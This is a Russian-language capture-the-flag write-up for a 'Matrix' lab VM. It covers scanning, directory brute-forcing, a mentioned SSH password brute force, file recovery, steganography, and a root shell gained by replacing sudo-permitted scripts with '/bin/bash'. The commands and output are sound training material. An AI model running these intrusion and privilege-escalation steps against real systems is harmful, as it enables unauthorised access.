Цель - получить флаг(получить права доступа пользователя root)(сложность: Medium)

Решение:

1.Узнаём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.24

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.24 -oN MatrixCTF.md
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-08 00:16 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating ARP Ping Scan at 00:16
  Scanning 10.0.2.24 [1 port]
  Completed ARP Ping Scan at 00:16, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 00:16
  Completed Parallel DNS resolution of 1 host. at 00:16, 2.01s elapsed
  Initiating SYN Stealth Scan at 00:16
  Scanning 10.0.2.24 [65535 ports]
  Discovered open port 21/tcp on 10.0.2.23
  Discovered open port 22/tcp on 10.0.2.23
  Discovered open port 2222/tcp on 10.0.2.23
  Completed SYN Stealth Scan at 00:17, 7.65s elapsed (65535 total ports)
  Initiating Service scan at 00:17
  Scanning 3 services on 10.0.2.23
  Completed Service scan at 00:17, 11.03s elapsed (3 services on 1 host)
  NSE: Script scanning 10.0.2.23.
  Initiating NSE at 00:17
  Completed NSE at 00:17, 30.02s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.07s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Nmap scan report for 10.0.2.24
  Host is up (0.00021s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  21/tcp   open  ftp     vsftpd 3.0.2
  22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   1024 57:73:54:b9:a1:3d:d8:63:66:d7:22:06:d8:32:b7:d1 (DSA)
  |   2048 16:c0:a6:fc:73:69:9e:e5:86:d2:23:9b:a2:a3:00:f2 (RSA)
  |   256 f7:c9:c9:fc:fb:12:d5:0a:9d:39:ee:e2:af:a1:7d:42 (ECDSA)
  |_  256 08:f1:e5:39:72:2b:a4:90:83:62:2c:73:9b:0d:fe:e9 (ED25519)
  2222/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
  |_ssh-hostkey: ERROR: Script execution failed (use -d to debug)
  | http-methods: 
  |_  Supported Methods: OPTIONS GET HEAD POST
  |_http-title: Welcome to the Matrix
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  MAC Address: 08:00:27:16:87:3A (Oracle VirtualBox virtual NIC)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 51.21 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Смотрим найденный http по 2222:
Ничего особенного тут не нашли
Тогда пробрутим наш url:
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.24:2222/
   🚩  In-Scope Url          │ 10.0.2.24
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       78l      239w     2454c http://10.0.2.24:2222/
  301      GET        9l       28w      313c http://10.0.2.24:2222/hidden => http://10.0.2.24:2222/hidden/
  404      GET        9l       33w      287c http://10.0.2.24:2222/Style%20Library
  404      GET        9l       34w      289c http://10.0.2.24:2222/neuf%20giga%20photo
  404      GET        9l       34w      296c http://10.0.2.24:2222/hidden/neuf%20giga%20photo
  404      GET        9l       33w      295c http://10.0.2.24:2222/hidden/Web%20References
  404      GET        9l       33w      285c http://10.0.2.24:2222/Donate%20Cash
  404      GET        9l       33w      292c http://10.0.2.24:2222/hidden/Donate%20Cash
  404      GET        9l       33w      289c http://10.0.2.24:2222/hidden/Site%20Map
  404      GET        9l       33w      283c http://10.0.2.24:2222/Gift%20Form
  404      GET        9l       33w      284c http://10.0.2.24:2222/New%20Folder
  404      GET        9l       33w      293c http://10.0.2.24:2222/hidden/Bequest%20Gift
  404      GET        9l       33w      291c http://10.0.2.24:2222/hidden/New%20Folder
  404      GET        9l       33w      292c http://10.0.2.24:2222/hidden/Site%20Assets
  [####################] - 17s    60002/60002   0s      found:14      errors:2261   
  [####################] - 16s    30000/30000   1837/s  http://10.0.2.24:2222/ 
  [####################] - 16s    30000/30000   1863/s  http://10.0.2.24:2222/hidden/
```
Посмотрим директорию /hidden:
Вот что на странице разработчика
```php
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>follow the white rabbit</title>
    <style>
        body {
            background-color: black;
            color: #00FF00; /* Matrix green */
            font-family: 'Courier New', Courier, monospace;
            text-align: center;
            padding: 50px;
            margin: 0;
        }
        pre {
            white-space: pre-wrap; 
            font-size: 1.5em; 
            line-height: 1.2em; 
        }
    </style>
</head>
<body>
    <pre>
                    (`.         ,-,
                    ` `.    ,;' /
                     `.  ,'/ .'
                      `. X /.'
            .-;--''--.._` ` (
          .'            /   `
         ,           ` '   Q '
         ,         ,   `._    \
      ,.|         '     `-.;_'
      :  . `  ;    `  ` --,.._;
       ' `    ,   )   .'
          `._ ,  '   /_
             ; ,''-,;' ``-
              ``-..__``--`

              <!-- The truth is hidden in the details. Remember, it's all about perception. Follow the white rabbit, and look closer.
                wh1t3R.jpg
              -->
    </pre>
</body>
</html>
```

Скачаем wh1t3R.jpg и посмотрим её метаданные:
```bash
  exiftool wh1t3R.jpg

  ExifTool Version Number         : 13.55
  File Name                       : rabbit.jpg
  Directory                       : .
  File Size                       : 38 kB
  File Modification Date/Time     : 2026:08:08 00:23:10-04:00
  File Access Date/Time           : 2026:08:08 00:23:42-04:00
  File Inode Change Date/Time     : 2026:08:08 00:23:10-04:00
  File Permissions                : -rw-rw-r--
  File Type                       : JPEG
  File Type Extension             : jpg
  MIME Type                       : image/jpeg
  JFIF Version                    : 1.01
  Resolution Unit                 : None
  X Resolution                    : 1
  Y Resolution                    : 1
  XMP Toolkit                     : Image::ExifTool 9.46
  Author                          : user: neo
  Comment                         : follow the white rabbit...
  Image Width                     : 564
  Image Height                    : 564
  Encoding Process                : Progressive DCT, Huffman coding
  Bits Per Sample                 : 8
  Color Components                : 1
  Image Size                      : 564x564
  Megapixels                      : 0.318
```
Нашли в юзерах neo => можно попробовать пробрутить пароль по ssh соединению:
(если использовать файл rockyou.txt, то брутфорс будет идти довольно долго)
Вывело neo:iknowkungfu
Итог:
```bash
  ssh neo@10.0.2.24              
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  neo@10.0.2.24's password: 
  Welcome to Ubuntu 14.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com/
  
    System information as of Sun Aug  9 12:17:42 +04 2026
  
    System load: 0.0               Memory usage: 1%   Processes:       88
    Usage of /:  6.1% of 22.51GB   Swap usage:   0%   Users logged in: 0
  
    Graph this data and manage this system at:
      https://landscape.canonical.com/
  
  Your Hardware Enablement Stack (HWE) is supported until April 2019.
  Last login: Sat Aug  8 18:51:31 2026 from 10.0.2.15
  neo@matrix:~$
```

4.Посмотрим что интересного есть у этого пользователя:
```bash
  neo@matrix:~$ ls
  hint.txt
  neo@matrix:~$ cat hint.txt 
  
  “In the Matrix, nothing truly disappears. 
          Look beyond the visible. 
                  Explore the hidden sectors to restore what was lost.”
  
  neo@matrix:~$ ls -la
  total 36
  drwx------ 4 neo  neo  4096 Aug 11 08:25 .
  drwxr-xr-x 5 root root 4096 Aug 17  2024 ..
  -rw------- 1 neo  neo  1303 Aug 17  2024 .bash_history
  -rw-r--r-- 1 neo  neo   220 Aug 17  2024 .bash_logout
  -rw-r--r-- 1 neo  neo  3637 Aug 17  2024 .bashrc
  drwx------ 2 neo  neo  4096 Aug 11 08:25 .cache
  drwxr-xr-x 3 neo  neo  4096 Aug 11 08:28 .hidden
  -rw-r--r-- 1 root root  132 Aug 17  2024 hint.txt
  -rw-r--r-- 1 neo  neo   675 Aug 17  2024 .profile
  neo@matrix:~$ cd .hidden/
  neo@matrix:~/.hidden$ ls
  disk_image.img
```
Нашли img файл. Попробуем восстановить возможные удалённые файлы с помощью ```bash extundelete --restore-all```:
```
  extundelete — это утилита для восстановления удалённых файлов с файловых систем ext3/ext4 (Linux).
      
  Когда вы удаляете файл в Linux, он физически остаётся на диске, пока его место не будет перезаписано новыми данными. extundelete ищет эти "остатки" и восстанавливает их.
```
```bash
  neo@matrix:~/.hidden$ extundelete --restore-all disk_image.img 
  WARNING: Extended attributes are not restored.
  Loading filesystem metadata ... 13 groups loaded.
  Loading journal descriptors ... 24 descriptors loaded.
  Searching for recoverable inodes in directory / ... 
  2 recoverable inodes found.
  Looking through the directory structure for deleted files ... 
  Restored inode 12 to file RECOVERED_FILES/image.jpg.v1
  Restored inode 13 to file RECOVERED_FILES/flag.txt.v1
  0 recoverable inodes still lost.
  neo@matrix:~/.hidden$ ls
  disk_image.img  RECOVERED_FILES
  neo@matrix:~/.hidden$ cd RECOVERED_FILES/
  neo@matrix:~/.hidden/RECOVERED_FILES$ ls
  flag.txt image.jpg
  neo@matrix:~/.hidden/RECOVERED_FILES$ cat flag.txt
  CTF{D3L3T3D_FL4G}
```
Восстановили какую-то информацию - 1й флаг и .jpg. Пробуем вытащить скрытую информацию из этого jpg:
```bash
  neo@matrix:~/.hidden/RECOVERED_FILES$ steghide extract -sf image.jpg
  Enter passphrase:
  wrote extracted data to "backup.txt".
  neo@matrix:~/.hidden/RECOVERED_FILES$ ls
  backup.txt  flag.txt  image.jpg
  neo@matrix:~/.hidden/RECOVERED_FILES$ cat  backup.txt 
  ??????????????? ????????
  ??????????? ?????????????
  ?????????? ?????????????????
  dHJpbml0eSBQMnNzdzByZA==
  ????????????? ???????????????
  ???????????????? ?????????????
  ?????? ?????????????
  ?????? ???????
  ????????? ?????????????
```
Нашли файл со строкой, шифровонной по base64. Расшифруем:
```bash
  neo@matrix:~/.hidden/RECOVERED_FILES$ echo 'dHJpbml0eSBQMnNzdzByZA==' | base64 -d
  trinity P2ssw0rd
```
Попробуем зайти по найденным логину и паролю через ssh:
```bash
  neo@matrix:~/.hidden/RECOVERED_FILES$ su trinity
  Password: 
  trinity@matrix:/home/neo/.hidden/RECOVERED_FILES$ sudo -l
  Matching Defaults entries for trinity on matrix:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User trinity may run the following commands on matrix:
      (morpheus) NOPASSWD: /home/trinity/clock.sh
  trinity@matrix:/home/neo/.hidden/RECOVERED_FILES$ cd /home/trinity
  trinity@matrix:~$ ls 
  flag.txt
  trinity@matrix:~$ cat flag.txt 
  CTF{N30_th3_0n3}
```
Мы зашли и нашли 2й флаг, а также то, что файл clock.sh может исполнятся пользователем morpheus с sudo без пароля. Создадим его с нужным нам скриптом и запустим:
```bash
  trinity@matrix:~$ touch clock.sh
  trinity@matrix:~$ echo '/bin/bash' > clock.sh 
  trinity@matrix:~$ chmod +x clock.sh 
  trinity@matrix:~$ sudo -u morpheus /home/trinity/clock.sh
  morpheus@matrix:~$
```
И мы morpheus!

```bash
  morpheus@matrix:~$ sudo -l
  Matching Defaults entries for morpheus on matrix:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User morpheus may run the following commands on matrix:
      (ALL) NOPASSWD: /home/morpheus/escape.sh
  morpheus@matrix:~$ cd /home/morpheus/
  morpheus@matrix:/home/morpheus$ ls
  escape.sh
  morpheus@matrix:/home/morpheus$ ls -la
  total 28
  drwxr-xr-x 2 morpheus morpheus 4096 Aug 17  2024 .
  drwxr-xr-x 5 root     root     4096 Aug 17  2024 ..
  -rw------- 1 morpheus morpheus  629 Aug 17  2024 .bash_history
  -rw-r--r-- 1 morpheus morpheus  220 Aug 17  2024 .bash_logout
  -rw-r--r-- 1 morpheus morpheus 3637 Aug 17  2024 .bashrc
  -rw-r--r-- 1 root     root      104 Aug 17  2024 escape.sh
  -rw-r--r-- 1 morpheus morpheus  675 Aug 17  2024 .profile
  morpheus@matrix:/home/morpheus$ cat escape.sh 
  #!/bin/bash
  
  echo "“The Matrix is everywhere. It is all around you. Even now, in this very room.” "
```
Мы нашли информацию, о том, что скрипт escape.sh может исполнятся с sudo без пароля. Но также, мы замечаем, что ничего мы сейчас сделать с этим файлом не можем, так как файл полностью под рутом. Значит, попробуем его удалить и перезаписать под нашим пользователем:
```bash
  echo "“The Matrix is everywhere. It is all around you. Even now, in this very room.” "
  morpheus@matrix:/home/morpheus$ rm escape.sh 
  rm: remove write-protected regular file ‘escape.sh’? y
  morpheus@matrix:/home/morpheus$ ls
  morpheus@matrix:/home/morpheus$ touch escape.sh
  morpheus@matrix:/home/morpheus$ echo '/bin/bash' > escape.sh 
  morpheus@matrix:/home/morpheus$ chmod +x escape.sh
  morpheus@matrix:/home/morpheus$ sudo ./escape.sh 
  root@matrix:/home/morpheus# id
  uid=0(root) gid=0(root) groups=0(root)
  root@matrix:/home/morpheus# cd /root
  root@matrix:/root# ls
  root.txt
  root@matrix:/root# cat root.txt 
   _  _  _       _                                               _             
  (_)(_)(_)     | |                            _             _  | |            
   _  _  _ _____| | ____ ___  ____  _____    _| |_ ___     _| |_| |__  _____   
  | || || | ___ | |/ ___) _ \|    \| ___ |  (_   _) _ \   (_   _)  _ \| ___ |  
  | || || | ____| ( (__| |_| | | | | ____|    | || |_| |    | |_| | | | ____|  
   \_____/|_____)\_)____)___/|_|_|_|_____)     \__)___/      \__)_| |_|_____)  
                                                                               
                           _                       _     _                     
                          | |                     | |   | |                    
          ____ _____ _____| |    _ _ _  ___   ____| | __| |                    
         / ___) ___ (____ | |   | | | |/ _ \ / ___) |/ _  |                    
        | |   | ____/ ___ | |   | | | | |_| | |   | ( (_| |_                   
        |_|   |_____)_____|\_)   \___/ \___/|_|    \_)____(_)                  
                                                                               
                  CTF{Y0u_H4v3_4w4k3n3d_T3H_R34L_W0RLD}
```
И вот мы получили права доступа пользователя root и нашли наш последний флаг)
